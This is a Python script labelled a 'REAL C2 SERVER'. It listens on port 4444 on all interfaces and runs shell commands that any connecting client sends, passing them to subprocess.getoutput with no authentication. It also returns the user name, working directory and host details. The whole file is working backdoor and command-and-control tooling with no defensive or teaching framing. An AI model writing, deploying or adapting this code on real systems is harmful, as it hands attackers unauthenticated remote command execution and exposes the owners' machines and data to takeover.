import socket
import threading
import json
import subprocess
import os
import platform

def execute_command(command):
    try:
        if command == 'whoami':
            return subprocess.getoutput('whoami')
        elif command == 'pwd':
            return os.getcwd()
        elif command == 'systeminfo':
            return f"System: {platform.system()} {platform.release()}\nHostname: {platform.node()}\nUser: {os.getenv('USER')}"
        elif command.startswith('shell '):
            return subprocess.getoutput(command[6:])
        else:
            return f"Command executed: {command}"
    except Exception as e:
        return f"Error: {str(e)}"

def handle_client(client_socket, addr):
    client_id = f"{addr[0]}:{addr[1]}"
    print(f"🎯 REAL CLIENT CONNECTED: {client_id}")
    
    try:
        while True:
            length_data = client_socket.recv(4)
            if not length_data:
                break
                
            data_length = int.from_bytes(length_data, byteorder='big')
            chunks = []
            bytes_received = 0
            
            while bytes_received < data_length:
                chunk = client_socket.recv(min(4096, data_length - bytes_received))
                if not chunk:
                    break
                chunks.append(chunk)
                bytes_received += len(chunk)
            
            if chunks:
                data = json.loads(b''.join(chunks).decode('utf-8'))
                if data.get('type') == 'command':
                    command = data.get('command')
                    print(f"📡 Executing: {command}")
                    
                    result = execute_command(command)
                    response = {
                        'type': 'command_result',
                        'command': command,
                        'output': result
                    }
                    
                    json_response = json.dumps(response).encode('utf-8')
                    client_socket.send(len(json_response).to_bytes(4, byteorder='big'))
                    client_socket.send(json_response)
                    
    except Exception as e:
        print(f"Client {client_id} disconnected: {e}")
    finally:
        client_socket.close()

def start_server():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind(('0.0.0.0', 4444))
    server.listen(5)
    print("🚀 REAL C2 SERVER STARTED on port 4444")
    print("📡 Waiting for REAL clients...")
    
    while True:
        client_socket, addr = server.accept()
        thread = threading.Thread(target=handle_client, args=(client_socket, addr))
        thread.daemon = True
        thread.start()

if __name__ == "__main__":
    start_server()
